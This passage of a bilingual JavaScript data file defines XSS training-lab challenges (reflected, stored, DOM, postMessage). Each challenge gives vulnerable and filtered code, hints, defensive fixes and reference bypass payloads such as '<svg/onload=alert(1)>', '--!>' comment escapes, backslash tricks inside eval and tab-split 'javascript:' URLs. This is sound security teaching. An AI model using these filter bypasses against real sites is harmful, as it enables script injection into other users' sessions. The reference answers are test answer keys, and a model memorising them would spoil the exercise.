      { id: "s03-plantilla", kind: "reflected", ctx: "tpl", lvl: 2, wstg: "CLNT-02",
        t: L("El saludo con backticks", "The backtick greeting"),
        brief: L("El saludo se arma con una plantilla de JavaScript: `Hola, …`.", "The greeting is built with a JavaScript template: `Hello, …`."),
        field: { label: L("Parámetro nombre de /bienvenida", "nombre parameter of /welcome"), ph: "Ana", where: "param", name: "nombre" },
        code: {
          u: "<script>var saludo = `Hola, <?= $nombre_sin_backticks ?>`;</script>",
          r: "$n = str_replace('`', '\\`', $_GET['nombre']);\n$n = preg_replace('/alert|confirm|prompt/i', '[bloqueado]', $n);\n?><script>var saludo = `Hola, <?= $n ?>`;</script>",
        },
        build: (P, k) => {
          let n = P.replace(/`/g, "\\`").replace(/<\/script/gi, "");
          if (k === "r") n = F.noAlertWord(n);
          return page({ path: "/bienvenida?nombre=" + enc(P), body: `<h1>Bienvenida</h1><div class="box"><p id="s"></p></div><script>var saludo = \`Hola, ${n}\`; document.getElementById('s').textContent = saludo;<\/script>` });
        },
        hints: [
          L("Los backticks no se pueden cerrar, pero dentro de ellos hay otra forma de ejecutar código.", "You cannot close the backticks, but inside them there is another way to run code."),
          L("Usuario: ${…} evalúa lo que pongas dentro.", "User: ${…} evaluates whatever you put inside."),
          L("Root: alert está bloqueado. ¿Qué otras funciones de prueba acepta el laboratorio?", "Root: alert is blocked. What other proof functions does the lab accept?"),
        ],
        ref: { u: "${alert(1)}", r: "${print()}" },
        why: L("Una plantilla con backticks es código: la interpolación se evalúa sin necesidad de romper la cadena. Bloquear nombres de funciones es una lista negra más.", "A backtick template is code: interpolation is evaluated without breaking the string. Blocking function names is just another blocklist."),
        fix: L("No generes JavaScript con datos del usuario. Pasa el dato como valor (atributo data- o JSON) y construye el texto en el cliente con textContent.", "Do not generate JavaScript from user data. Pass the data as a value (data- attribute or JSON) and build the text on the client with textContent."),
      },
      { id: "s03-onclick", kind: "reflected", ctx: "js", lvl: 3, wstg: "INPV-01",
        t: L("El onclick con la cadena codificada", "The onclick with the encoded string"),
        brief: L("El botón «Ver detalle» llama a abrir('nombre') y el servidor codifica el nombre con htmlspecialchars.", "The «Ver detalle» button calls abrir('name') and the server encodes the name with htmlspecialchars."),
        field: { label: L("Parámetro p de /ficha", "p parameter of /product"), ph: "Mochila Nimbo", where: "param", name: "p" },
        code: {
          u: "<button onclick=\"abrir('<?= htmlspecialchars($_GET['p'], ENT_QUOTES) ?>')\">Ver detalle</button>",
          r: "$p = preg_replace('/alert|prompt|confirm/i', '[bloqueado]', $_GET['p']);\n?><button onclick=\"abrir('<?= htmlspecialchars($p, ENT_QUOTES) ?>')\">Ver detalle</button>",
        },
        build: (P, k) => page({ path: "/ficha?p=" + enc(P), body: `<h1>Ficha</h1><div class="box"><p>Zapatilla Nimbo</p><button onclick="abrir('${F.html(k === "r" ? F.noAlertWord(P) : P)}')">Ver detalle</button></div><script>function abrir(n){document.title=n}<\/script>` }),
        hints: [
          L("El dato ya está codificado, pero va dentro de un atributo HTML y, después, dentro de JavaScript. ¿En qué orden las interpreta el navegador?", "The data is already encoded, but it sits inside an HTML attribute and then inside JavaScript. In what order does the browser read them?"),
          L("Usuario: el navegador decodifica las entidades del atributo ANTES de ejecutar el JavaScript, así que &#39; vuelve a ser una comilla simple.", "User: the browser decodes the attribute's entities BEFORE running the JavaScript, so &#39; becomes a single quote again."),
          L("Root: alert, prompt y confirm están vetados. ¿Qué otra función de prueba acepta el laboratorio?", "Root: alert, prompt and confirm are banned. What other proof function does the lab accept?"),
        ],
        ref: { u: "');alert(1)//", r: "');print()//" },
        why: L("Dentro de un manejador onclick, la codificación HTML no protege la cadena JavaScript: las entidades se deshacen al leer el atributo y la comilla vuelve a cerrar la cadena. Hacen falta dos codificaciones, una por contexto.", "Inside an onclick handler, HTML encoding does not protect the JavaScript string: entities are undone when the attribute is read and the quote closes the string again. Two encodings are needed, one per context."),
        fix: L("No pongas datos en manejadores en línea. Guarda el valor en un atributo data-nombre (codificado para HTML) y engancha el evento con addEventListener, leyendo this.dataset.nombre.", "Do not put data in inline handlers. Store the value in a data-name attribute (HTML-encoded) and attach the event with addEventListener, reading this.dataset.name."),
      },
    ]},

  /* ---------------- S04 ---------------- */
  { id: "s04", icon: "database", mins: 45, wstg: ["INPV-01", "INPV-02"],
    title: L("Reflejado y almacenado", "Reflected and stored"),
    goal: L("Distinguir dónde vive el payload y saltar filtros de espacios y de eventos.", "Tell where the payload lives and bypass space and event filters."),
    theory: [
      L("Reflejado: el payload va en la petición (URL, formulario, cabecera) y vuelve en esa misma respuesta. Para explotarlo hay que hacer que la víctima abra un enlace preparado.", "Reflected: the payload rides in the request (URL, form, header) and comes back in that same response. Exploiting it requires getting the victim to open a crafted link."),
      L("Almacenado: el payload se guarda (comentarios, perfiles, tickets) y se sirve a todo el que visita la página, incluidos administradores. Por eso suele tener más impacto.", "Stored: the payload is saved (comments, profiles, tickets) and served to everyone who visits the page, admins included. That is why it usually has more impact."),
      L("Los filtros de «espacios» y de «on…=» se saltan con la gramática de HTML: una barra / separa atributos igual que un espacio, y tras un valor entre comillas puede venir otro atributo sin separación.", "«Space» and «on…=» filters fall to HTML grammar: a slash / separates attributes just like a space, and after a quoted value another attribute can follow with no gap."),
      L("WSTG-INPV-02 pide localizar dónde se guarda la entrada y dónde se muestra después: a menudo es otra página distinta.", "WSTG-INPV-02 asks you to find where input is stored and where it is shown later: often a different page."),
    ],
    res: ["psrefl", "psstored", "owprev"],
    ch: [
      { id: "s04-404", kind: "reflected", ctx: "html", lvl: 2, wstg: "INPV-01",
        t: L("La página 404 que repite la ruta", "The 404 page that echoes the path"),
        brief: L("La página de error muestra la ruta que no existe.", "The error page shows the path that does not exist."),
        field: { label: L("Ruta pedida (tras /)", "Requested path (after /)"), ph: "ofertas-verano", where: "path", name: "ruta" },
        code: {
          u: "<p>No encontramos <b>/<?= $ruta ?></b></p>",
          r: "$ruta = preg_replace('/\\s+/', '', $ruta);             // sin espacios\n$ruta = preg_replace('#</?script[^>]*>#i', '', $ruta);\n?><p>No encontramos <b>/<?= $ruta ?></b></p>",
        },
        build: (P, k) => page({ path: "/" + P.slice(0, 60), body: `<h1>404</h1><div class="box"><p>No encontramos <b>/${k === "r" ? F.stripScriptCI(F.noSpaces(P)) : P}</b></p><p class="muted">Vuelve al inicio.</p></div>` }),
        hints: [
          L("Tu ruta se pinta en el cuerpo HTML.", "Your path is printed in the HTML body."),
          L("Usuario: cualquier etiqueta con script o evento vale.", "User: any tag with a script or an event works."),
          L("Root: sin espacios ni <script>. En HTML, la barra / separa el nombre de la etiqueta de su atributo. Piensa en <svg> y onload.", "Root: no spaces and no <script>. In HTML, a slash / separates the tag name from its attribute. Think of <svg> and onload."),
        ],
        ref: { u: "<script>alert(1)</script>", r: "<svg/onload=alert(1)>" },
        why: L("Quitar espacios no impide separar atributos: la barra hace el mismo papel para el analizador HTML. En la vida real el navegador envía < y > de la ruta codificados (%3C, %3E); el fallo existe cuando el servidor o el framework decodifica la ruta antes de pintarla, algo habitual en rutas con parámetros.", "Removing spaces does not stop attribute separation: the slash plays the same role for the HTML parser. In real life the browser sends < and > in the path encoded (%3C, %3E); the bug exists when the server or framework decodes the path before printing it, which is common with routed parameters."),
        fix: L("Codifica la ruta al mostrarla (y mejor no la muestres). Normalizar o borrar caracteres nunca sustituye a la codificación.", "Encode the path when showing it (or better, do not show it). Normalising or deleting characters never replaces encoding."),
      },
      { id: "s04-libro", kind: "stored", ctx: "html", lvl: 2, wstg: "INPV-02",
        t: L("El libro de visitas que lee el admin", "The guestbook the admin reads"),
        brief: L("Tu comentario se guarda y aparece en la moderación. El marco muestra la vista del administrador.", "Your comment is saved and shows up in moderation. The frame shows the admin's view."),
        field: { label: L("Comentario (se guarda)", "Comment (saved)"), ph: "¡Gran tienda!", where: "form", name: "comentario" },
        code: {
          u: "// guardar\n$db->insert('comentarios', ['texto' => $_POST['comentario']]);\n// mostrar (panel de moderación)\nforeach ($comentarios as $c) echo \"<li>{$c['texto']}</li>\";",
          r: "$t = preg_replace('#</?script[^>]*>#i', '', $_POST['comentario']);\n$t = preg_replace('/\\son\\w+\\s*=/i', ' x=', $t);    // « onxxx=» precedido de espacio\n$db->insert('comentarios', ['texto' => $t]);",
        },
        build: (P, k) => {
          const t = k === "r" ? F.noOnSpace(F.stripScriptCI(P)) : P;
          return page({ site: "Aurora · moderación", path: "/admin/comentarios", body: `<h1>Comentarios pendientes</h1><ul class="box"><li>Llegó rápido, gracias. <small class="muted">· Marta</small></li><li>¿Tenéis la talla 44? <small class="muted">· Luis</small></li><li>${t} <small class="muted">· tú</small></li></ul>` });
        },
        hints: [
          L("Lo que envías se guarda y lo verá otra persona más tarde: el administrador.", "What you send is stored and someone else will see it later: the admin."),
          L("Usuario: no hay filtro; vale tu primer payload.", "User: no filter; your first payload works."),
          L("Root: el filtro necesita un espacio antes de on…=. Tras un valor entre comillas, el siguiente atributo puede ir pegado.", "Root: the filter needs a space before on…=. After a quoted value, the next attribute can follow with no gap."),
        ],
        ref: { u: "<script>alert(1)</script>", r: "<img src=\"x\"onerror=alert(1)>" },
        why: L("El filtro asume que los atributos van separados por espacios. El analizador HTML acepta otras separaciones, así que la expresión regular no ve el evento.", "The filter assumes attributes are separated by spaces. The HTML parser accepts other separators, so the regex misses the event."),
        fix: L("Guarda el dato tal cual y codifícalo al mostrarlo. Si necesitas HTML enriquecido, pásalo por un saneador probado como DOMPurify (o HTML Purifier en PHP). Añade una CSP como segunda capa.", "Store data as is and encode it on output. If you need rich HTML, run it through a proven sanitiser like DOMPurify (or HTML Purifier in PHP). Add a CSP as a second layer."),
      },
      { id: "s04-comentario", kind: "reflected", ctx: "html", lvl: 2, wstg: "INPV-01",
        t: L("El comentario HTML que delata", "The telltale HTML comment"),
        brief: L("La página de gracias deja un comentario con el origen de la visita para analítica.", "The thank-you page leaves a comment with the visit's origin for analytics."),
        field: { label: L("Parámetro ref de /gracias", "ref parameter of /thanks"), ph: "newsletter", where: "param", name: "ref" },
        code: {
          u: "<!-- visita desde: <?= $_GET['ref'] ?> -->",
          r: "$r = str_replace('-->', '', $_GET['ref']);   // una pasada\n?><!-- visita desde: <?= $r ?> -->",
        },
        build: (P, k) => page({ path: "/gracias?ref=" + enc(P), body: `<h1>Gracias</h1><div class="box"><p>Pedido enviado.</p></div><!-- visita desde: ${k === "r" ? P.replace(/-->/g, "") : P} -->` }),
        hints: [
          L("No se ve en la página, pero está en el código fuente: mira la pestaña «Respuesta HTML». Estás dentro de un comentario.", "You cannot see it on the page, but it is in the source: check the «HTML response» tab. You are inside a comment."),
          L("Usuario: cierra el comentario con --> y escribe HTML normal a continuación.", "User: close the comment with --> and write normal HTML after it."),
          L("Root: --> está vetado. El analizador HTML también cierra un comentario con --!>.", "Root: --> is banned. The HTML parser also closes a comment with --!>."),
        ],
        ref: { u: "--><img src=x onerror=alert(1)>", r: "--!><img src=x onerror=alert(1)>" },
        why: L("Un comentario no es un lugar seguro: el analizador HTML lo cierra con --> y, por tolerancia con el HTML antiguo, también con --!>. Lo que no se ve en pantalla se puede explotar igual.", "A comment is not a safe place: the HTML parser closes it with --> and, out of tolerance for old HTML, also with --!>. What is not visible on screen can be exploited just the same."),
        fix: L("No pintes datos del usuario en comentarios. Si los necesitas para depurar, regístralos en el servidor y codifica con htmlspecialchars: < y > ya no cierran nada.", "Do not print user data in comments. If you need them for debugging, log them on the server and encode with htmlspecialchars: < and > no longer close anything."),
      },
    ]},

  /* ---------------- S05 ---------------- */
  { id: "s05", icon: "waypoints", mins: 75, wstg: ["CLNT-01", "CLNT-02", "CLNT-11"],
    title: L("DOM XSS: fuentes y sumideros", "DOM XSS: sources and sinks"),
    goal: L("Seguir el dato desde la fuente (hash, query) hasta el sumidero (innerHTML, document.write, eval, href).", "Follow the data from the source (hash, query) to the sink (innerHTML, document.write, eval, href)."),
    theory: [
      L("En el XSS basado en DOM el servidor puede ser perfecto: el fallo está en el JavaScript del cliente, que toma una fuente controlable (location.hash, location.search, postMessage, localStorage) y la lleva a un sumidero peligroso.", "In DOM-based XSS the server can be flawless: the bug is in client JavaScript that takes a controllable source (location.hash, location.search, postMessage, localStorage) into a dangerous sink."),
      L("Sumideros de HTML: innerHTML, outerHTML, insertAdjacentHTML, document.write. Sumideros de código: eval, Function, setTimeout con cadena. Sumideros de URL: location, a.href, iframe.src.", "HTML sinks: innerHTML, outerHTML, insertAdjacentHTML, document.write. Code sinks: eval, Function, setTimeout with a string. URL sinks: location, a.href, iframe.src."),
      L("innerHTML no ejecuta etiquetas <script>, pero sí los eventos de otras etiquetas. El fragmento (#…) ni siquiera llega al servidor, así que ningún WAF lo ve.", "innerHTML does not run <script> tags, but it does run other tags' events. The fragment (#…) never even reaches the server, so no WAF sees it."),
      L("Para auditarlo (WSTG-CLNT-01) lee el JavaScript: busca las fuentes, síguelas y anota en qué sumidero acaban.", "To audit it (WSTG-CLNT-01) read the JavaScript: find the sources, follow them and note which sink they reach."),
    ],
    res: ["psdom", "owdom", "psmsg", "pbox"],
    ch: [
      { id: "s05-hash", kind: "dom", ctx: "dom", lvl: 2, wstg: "CLNT-01",
        t: L("Hola por el hash", "Hello through the hash"),
        brief: L("La bienvenida lee tu nombre del fragmento #… y lo mete con innerHTML.", "The welcome reads your name from the #… fragment and inserts it with innerHTML."),
        field: { label: L("Fragmento (lo que va tras #)", "Fragment (after #)"), ph: "Ana", where: "hash", name: "hash" },
        code: {
          u: "var n = decodeURIComponent(location.hash.slice(1));\ndocument.getElementById('hola').innerHTML = 'Hola, ' + n;",
          r: "var n = decodeURIComponent(location.hash.slice(1));\nif (/<script|onerror|onload/i.test(n)) n = 'invitado';\ndocument.getElementById('hola').innerHTML = 'Hola, ' + n;",
        },
        build: (P, k) => page({ path: "/bienvenida", hash: P, body: `<h1>Bienvenida</h1><div class="box"><p id="hola"></p></div><script>var n=''; try { n = decodeURIComponent(location.hash.slice(1)); } catch (e) { n = location.hash.slice(1); }${k === "r" ? " if (/<script|onerror|onload/i.test(n)) n = 'invitado';" : ""} document.getElementById('hola').innerHTML = 'Hola, ' + n;<\/script>` }),
        hints: [
          L("Fuente: location.hash. Sumidero: innerHTML. Prueba primero un <script>… y fíjate en que no se ejecuta.", "Source: location.hash. Sink: innerHTML. Try a <script> first… and notice it does not run."),
          L("Usuario: innerHTML sí ejecuta eventos: una imagen rota con onerror.", "User: innerHTML does run events: a broken image with onerror."),
          L("Root: onerror y onload están vetados. <details open> dispara ontoggle al insertarse.", "Root: onerror and onload are banned. <details open> fires ontoggle when inserted."),
        ],
        ref: { u: "<img src=x onerror=alert(1)>", r: "<details open ontoggle=alert(1)>" },
        why: L("El dato nunca pasa por el servidor: el propio JavaScript lo lleva de la fuente al sumidero. La lista negra olvida decenas de eventos.", "The data never goes through the server: the page's own JavaScript carries it from source to sink. The blocklist forgets dozens of events."),
        fix: L("Usa textContent para texto. Si de verdad necesitas HTML, DOMPurify.sanitize(n) antes de innerHTML, y activa Trusted Types (require-trusted-types-for 'script') para que el navegador vete los sumideros sin política.", "Use textContent for text. If you really need HTML, DOMPurify.sanitize(n) before innerHTML, and enable Trusted Types (require-trusted-types-for 'script') so the browser blocks sinks without a policy."),
      },
      { id: "s05-pixel", kind: "dom", ctx: "dom", lvl: 2, wstg: "CLNT-01",
        t: L("El píxel de seguimiento con document.write", "The tracking pixel with document.write"),
        brief: L("Un script de analítica escribe un <img> con el parámetro ref de la URL.", "An analytics script writes an <img> with the ref parameter from the URL."),
        field: { label: L("Parámetro ref (query)", "ref parameter (query)"), ph: "newsletter", where: "search", name: "ref" },
        code: {
          u: "var ref = new URLSearchParams(location.search).get('ref') || '';\ndocument.write('<img src=\"/pixel.gif?ref=' + ref + '\">');",
          r: "var ref = new URLSearchParams(location.search).get('ref') || '';\nref = ref.replace(/</g, '&lt;').replace(/>/g, '&gt;');\ndocument.write('<img src=\"/pixel.gif?ref=' + ref + '\">');",
        },
        build: (P, k) => page({ path: "/inicio", search: "ref=" + enc(P), body: `<h1>Inicio</h1><div class="box"><p>Novedades de la semana.</p></div><script>var ref = new URLSearchParams(location.search).get('ref') || '';${k === "r" ? " ref = ref.replace(/</g, '&lt;').replace(/>/g, '&gt;');" : ""} document.write('<img alt="" width="1" height="1" src="/pixel.gif?ref=' + ref + '">');<\/script>` }),
        hints: [
          L("document.write escribe HTML real en mitad de la carga: tu texto acaba en el atributo src.", "document.write writes real HTML mid-load: your text ends up in the src attribute."),
          L("Usuario: cierra el atributo y la etiqueta, y abre un <script>.", "User: close the attribute and the tag, then open a <script>."),
          L("Root: sin < ni >, pero la comilla doble pasa. El píxel no llega a cargar, así que onerror salta solo.", "Root: no < or >, but the double quote gets through. The pixel never loads, so onerror fires by itself."),
        ],
        ref: { u: "\"><script>alert(1)</script>", r: "\" onerror=alert(1) x=\"" },
        why: L("document.write vuelve a pasar la cadena por el analizador HTML. Escapar solo < y > deja abiertos los atributos.", "document.write runs the string through the HTML parser again. Escaping only < and > leaves attributes open."),
        fix: L("Crea el elemento con la API del DOM: const i = new Image(); i.src = '/pixel.gif?ref=' + encodeURIComponent(ref). Sin document.write ni concatenar HTML.", "Build the element with the DOM API: const i = new Image(); i.src = '/pixel.gif?ref=' + encodeURIComponent(ref). No document.write, no HTML concatenation."),
      },
      { id: "s05-eval", kind: "dom", ctx: "eval", lvl: 3, wstg: "CLNT-02",
        t: L("El tema que pasa por eval", "The theme that goes through eval"),
        brief: L("El selector de tema reconstruye una línea de código con el parámetro tema y la evalúa.", "The theme picker rebuilds a line of code with the tema parameter and evaluates it."),
        field: { label: L("Parámetro tema (query)", "tema parameter (query)"), ph: "oscuro", where: "search", name: "tema" },
        code: {
          u: "var t = new URLSearchParams(location.search).get('tema') || 'claro';\neval('var tema = \"' + t + '\"; aplicar(tema);');",
          r: "var t = new URLSearchParams(location.search).get('tema') || 'claro';\nt = t.replace(/\"/g, '\\\\\"');            // escapa \" … pero no la barra invertida\neval('var tema = \"' + t + '\"; aplicar(tema);');",
        },
        build: (P, k) => page({ path: "/preferencias", search: "tema=" + enc(P), body: `<h1>Preferencias</h1><div class="box"><p>Tema actual: <b id="tm"></b></p></div><script>function aplicar(t){document.getElementById('tm').textContent=t}var t = new URLSearchParams(location.search).get('tema') || 'claro';${k === "r" ? " t = t.replace(/\"/g, '\\\\\"');" : ""} eval('var tema = "' + t + '"; aplicar(tema);');<\/script>` }),
        hints: [
          L("Tu texto acaba dentro de una cadena con comillas dobles que luego se evalúa como código.", "Your text ends up inside a double-quoted string that is then evaluated as code."),
          L("Usuario: cierra la comilla, ; y tu sentencia, y comenta el resto.", "User: close the quote, ; and your statement, then comment out the rest."),
          L("Root: cada \" se convierte en \\\". Si pones tú una barra antes, ¿qué escapa a qué?", "Root: each \" becomes \\\". If you add a backslash first, what escapes what?"),
        ],
        ref: { u: "\";alert(1)//", r: "\\\";alert(1)//" },
        why: L("Escapar la comilla sin escapar antes la barra invertida permite neutralizar el escape: \\\\ se queda como barra literal y la comilla vuelve a cerrar la cadena.", "Escaping the quote without first escaping the backslash lets you cancel the escape: \\\\ stays a literal backslash and the quote closes the string again."),
        fix: L("No uses eval, Function ni setTimeout con cadenas. Aquí basta con aplicar(t). Una CSP sin 'unsafe-eval' bloquea estos sumideros en todo el sitio.", "Do not use eval, Function or setTimeout with strings. Here aplicar(t) is enough. A CSP without 'unsafe-eval' blocks these sinks site-wide."),
      },
      { id: "s05-volver", kind: "dom", ctx: "url", lvl: 2, wstg: "CLNT-01",
        t: L("El enlace «Volver» del login", "The login «Back» link"),
        brief: L("Tras iniciar sesión, el enlace «Volver» apunta a lo que diga el parámetro next.", "After logging in, the «Back» link points to whatever the next parameter says."),
        field: { label: L("Parámetro next (query)", "next parameter (query)"), ph: "/cuenta", where: "search", name: "next" },
        code: {
          u: "var next = new URLSearchParams(location.search).get('next') || '/';\ndocument.getElementById('volver').href = next;",
          r: "var next = new URLSearchParams(location.search).get('next') || '/';\nif (next.indexOf('javascript:') === 0) next = '/';\ndocument.getElementById('volver').href = next;",
        },
        build: (P, k) => page({ path: "/login/ok", search: "next=" + enc(P), body: `<h1>Sesión iniciada</h1><div class="box"><p><a id="volver" href="/">Volver</a></p></div><script>var next = new URLSearchParams(location.search).get('next') || '/';${k === "r" ? " if (next.indexOf('javascript:') === 0) next = '/';" : ""} document.getElementById('volver').href = next;<\/script>` }),
        hints: [
          L("El sumidero es a.href y la víctima pulsa «Volver».", "The sink is a.href and the victim clicks «Back»."),
          L("Usuario: el esquema javascript: en el href.", "User: the javascript: scheme in the href."),
          L("Root: la comprobación distingue mayúsculas; el navegador, no.", "Root: the check is case-sensitive; the browser is not."),
        ],
        ref: { u: "javascript:alert(1)", r: "JavaScript:alert(1)" },
        why: L("Los esquemas de URL no distinguen mayúsculas (y admiten espacios y tabuladores delante). Comparar cadenas a mano casi siempre falla.", "URL schemes are case-insensitive (and allow leading spaces and tabs). Hand-rolled string comparisons almost always fail."),
        fix: L("Parsea con new URL(next, location.origin) y acepta solo rutas del mismo origen (u.origin === location.origin) con protocolo http: o https:. También evita la redirección abierta.", "Parse with new URL(next, location.origin) and accept only same-origin paths (u.origin === location.origin) with http: or https:. It also prevents open redirects."),
      },
      { id: "s05-mensaje", kind: "dom", ctx: "dom", lvl: 3, wstg: "CLNT-11",
        t: L("El widget que escucha postMessage", "The widget that listens to postMessage"),
        brief: L("La tienda acepta avisos de su widget de promociones por postMessage. Cualquier página que enmarque la tienda puede mandarle mensajes: aquí, la página del atacante manda el tuyo.", "The shop accepts notices from its promo widget via postMessage. Any page that frames the shop can message it: here, the attacker's page sends yours."),
        field: { label: L("Mensaje que envía la página atacante (e.data)", "Message the attacker's page sends (e.data)"), ph: "{\"tipo\":\"banner\",\"texto\":\"-20 % hoy\"}", where: "msg", name: "data" },
        code: {
          u: "window.addEventListener('message', function (e) {\n  // sin comprobar e.origin\n  document.getElementById('banner').innerHTML = e.data;\n});\n// página atacante: frames[0].postMessage(MENSAJE, '*')",
          r: "window.addEventListener('message', function (e) {\n  var m = JSON.parse(e.data);                         // sigue sin comprobar e.origin\n  if (m.tipo === 'banner') banner.textContent = m.texto;     // arreglado\n  if (m.tipo === 'cta' && !/javascript:/i.test(m.url))\n    document.getElementById('cta').href = m.url;        // la víctima pulsa «Ver oferta»\n});",
        },
        build: (P, k) => {
          const msg = JSON.stringify(P).replace(/</g, "\\u003c");
          const recv = k === "r"
            ? "var m; try { m = JSON.parse(e.data); } catch (x) { return; } if (!m || typeof m !== 'object') return; if (m.tipo === 'banner') document.getElementById('banner').textContent = String(m.texto); if (m.tipo === 'cta' && typeof m.url === 'string' && !/javascript:/i.test(m.url)) document.getElementById('cta').href = m.url;"
            : "document.getElementById('banner').innerHTML = e.data;";
          return page({ path: "/ofertas/widget", body: `<h1>Ofertas</h1><div class="box" id="banner">Cargando promoción…</div>${k === "r" ? `<p><a id="cta" href="/ofertas">Ver oferta</a></p>` : ""}<script>window.addEventListener('message', function (e) { ${recv} });<\/script><script>/* página del atacante (simulada): enmarca la tienda y le manda el mensaje */ setTimeout(function () { window.postMessage(${msg}, '*'); }, 30);<\/script>` });
        },
        hints: [
          L("postMessage es una fuente: cualquier ventana que enmarque o abra la tienda puede escribirle. Lo primero es ver si el receptor comprueba e.origin… y qué hace con e.data.", "postMessage is a source: any window that frames or opens the shop can write to it. First check whether the receiver verifies e.origin… and what it does with e.data."),
          L("Usuario: sin comprobar el origen, e.data acaba en innerHTML. Vale una imagen rota con onerror.", "User: with no origin check, e.data ends up in innerHTML. A broken image with onerror works."),
          L("Root: el mensaje es JSON y el sumidero es el href de «Ver oferta», que la víctima pulsa. El filtro busca «javascript:» literal, pero el analizador de URLs borra tabuladores y saltos de línea antes de leer el esquema. En JSON, un tabulador se escribe \\t.", "Root: the message is JSON and the sink is the «See offer» href, which the victim clicks. The filter looks for a literal «javascript:», but the URL parser strips tabs and newlines before reading the scheme. In JSON a tab is written \\t."),
        ],
        ref: { u: "<img src=x onerror=alert(1)>", r: "{\"tipo\":\"cta\",\"url\":\"java\\tscript:alert(1)\"}" },
        why: L("Un receptor de postMessage es una entrada más, y sin comprobar e.origin la controla cualquier web. En root, el analizador de URLs (WHATWG) elimina tabuladores y saltos de línea en cualquier posición: java⇥script: vuelve a ser javascript: después de que el filtro lo haya dado por bueno.", "A postMessage receiver is just another input, and without checking e.origin any site controls it. At root, the (WHATWG) URL parser strips tabs and newlines anywhere: java⇥script: becomes javascript: again after the filter has approved it."),
        fix: L("Comprueba e.origin contra una lista exacta (e.origin === 'https://promo.aurora.example', nunca indexOf ni expresiones abiertas), valida la forma del mensaje y no lleves sus datos a sumideros: textContent para texto y, para URLs, new URL(m.url, location.origin) con protocolo https: y el mismo origen.", "Check e.origin against an exact list (e.origin === 'https://promo.aurora.example', never indexOf or open regexes), validate the message shape and keep its data out of sinks: textContent for text and, for URLs, new URL(m.url, location.origin) with https: and the same origin."),
      },
      { id: "s05-outer", kind: "dom", ctx: "dom", lvl: 3, wstg: "CLNT-01",
        t: L("outerHTML y el atributo class", "outerHTML and the class attribute"),
        brief: L("La etiqueta de color sustituye su propio elemento con outerHTML y toma la clase del fragmento #…", "The colour tag replaces its own element with outerHTML and takes its class from the #… fragment."),
        field: { label: L("Fragmento (lo que va tras #)", "Fragment (after #)"), ph: "azul", where: "hash", name: "hash" },
        code: {
          u: "var c = decodeURIComponent(location.hash.slice(1));\netq.outerHTML = '<span class=\"tag ' + c + '\">Etiqueta</span>';",
          r: "var c = decodeURIComponent(location.hash.slice(1)).replace(/[<>\"]/g, '');\netq.outerHTML = \"<span class='tag \" + c + \"'>Etiqueta</span>\";",
        },
        build: (P, k) => page({ path: "/etiquetas", hash: P, body: `<h1>Etiquetas</h1><div class="box"><p id="etq">Etiqueta</p></div><script>var c=''; try { c = decodeURIComponent(location.hash.slice(1)); } catch (e) { c = location.hash.slice(1); } ${k === "r" ? "c = c.replace(/[<>\\\"]/g, ''); document.getElementById('etq').outerHTML = \"<span class='tag \" + c + \"'>Etiqueta</span>\";" : "document.getElementById('etq').outerHTML = '<span class=\"tag ' + c + '\">Etiqueta</span>';"}<\/script>` }),
        hints: [
          L("outerHTML sustituye el elemento entero y analiza el HTML nuevo igual que innerHTML. Tu dato cae dentro de un atributo class.", "outerHTML replaces the whole element and parses the new HTML just like innerHTML. Your data lands inside a class attribute."),
          L("Usuario: cierra las comillas dobles y añade un evento (la víctima pasa el ratón) o cierra la etiqueta y abre otra.", "User: close the double quotes and add an event (the victim hovers) or close the tag and open another."),
          L("Root: ya no pasan <, > ni \". Pero el atributo se escribe con comillas simples.", "Root: <, > and \" no longer get through. But the attribute is written with single quotes."),
        ],
        ref: { u: "x\" onmouseover=\"alert(1)", r: "x' onmouseover='alert(1)" },
        why: L("Es el mismo error que en el servidor, pero en el cliente: se arma HTML con texto y el navegador lo analiza. Quitar solo un tipo de comilla deja abierto el otro.", "It is the same mistake as on the server, but on the client: HTML is built from text and the browser parses it. Stripping only one kind of quote leaves the other open."),
        fix: L("No construyas HTML con cadenas. Crea el elemento con document.createElement y asigna la clase con classList.add (tras validarla contra una lista de nombres permitidos).", "Do not build HTML from strings. Create the element with document.createElement and assign the class with classList.add (after validating it against a list of allowed names)."),
      },
      { id: "s05-write", kind: "dom", ctx: "dom", lvl: 2, wstg: "CLNT-01",
        t: L("document.write con el fragmento", "document.write with the fragment"),
        brief: L("La página de resultados escribe «Resultados para: …» con document.write usando el fragmento #…", "The results page writes «Resultados para: …» with document.write using the #… fragment."),
        field: { label: L("Fragmento (lo que va tras #)", "Fragment (after #)"), ph: "zapatillas", where: "hash", name: "hash" },
        code: {
          u: "var q = decodeURIComponent(location.hash.slice(1));\ndocument.write('<p>Resultados para: ' + q + '</p>');",
          r: "var q = decodeURIComponent(location.hash.slice(1)).replace(/<script/gi, '');\ndocument.write('<p>Resultados para: ' + q + '</p>');",
        },
        build: (P, k) => page({ path: "/resultados", hash: P, body: `<h1>Resultados</h1><div class="box"><script>var q=''; try { q = decodeURIComponent(location.hash.slice(1)); } catch (e) { q = location.hash.slice(1); } ${k === "r" ? "q = q.replace(/<script/gi, '');" : ""} document.write('<p>Resultados para: ' + q + '</p>');<\/script></div>` }),
        hints: [
          L("Fuente: location.hash. Sumidero: document.write. A diferencia de innerHTML, este sí ejecuta los scripts que escribe.", "Source: location.hash. Sink: document.write. Unlike innerHTML, this one does run the scripts it writes."),
          L("Usuario: un <script> normal funciona.", "User: a plain <script> works."),
          L("Root: <script se elimina. Cualquier otra etiqueta con un evento sirve.", "Root: <script is removed. Any other tag with an event will do."),
        ],
        ref: { u: "<script>alert(1)</script>", r: "<img src=x onerror=alert(1)>" },
        why: L("document.write interpreta su argumento como HTML completo, scripts incluidos. Es un sumidero más peligroso que innerHTML y además bloquea el análisis de la página.", "document.write parses its argument as full HTML, scripts included. It is a more dangerous sink than innerHTML and it also blocks page parsing."),
        fix: L("Evita document.write. Para texto, textContent sobre un elemento ya existente; para HTML, DOMPurify con Trusted Types activado.", "Avoid document.write. For text, textContent on an existing element; for HTML, DOMPurify with Trusted Types enabled."),
      },
    ]},

  /* ---------------- S06 ---------------- */
  { id: "s06", icon: "shuffle", mins: 65, wstg: ["INPV-01"],
    title: L("Saltarse filtros débiles", "Bypassing weak filters"),
    goal: L("Romper filtros de mayúsculas, de etiquetas, de eventos y de paréntesis.", "Break case, tag, event and parenthesis filters."),
    theory: [
      L("Un filtro de lista negra intenta adivinar todo lo peligroso. Basta con encontrar una cosa que olvidó: otra forma de escribir la etiqueta, otra etiqueta, otro evento u otra forma de llamar a la función.", "A blocklist filter tries to guess everything dangerous. Finding one thing it forgot is enough: another spelling of the tag, another tag, another event or another way to call the function."),
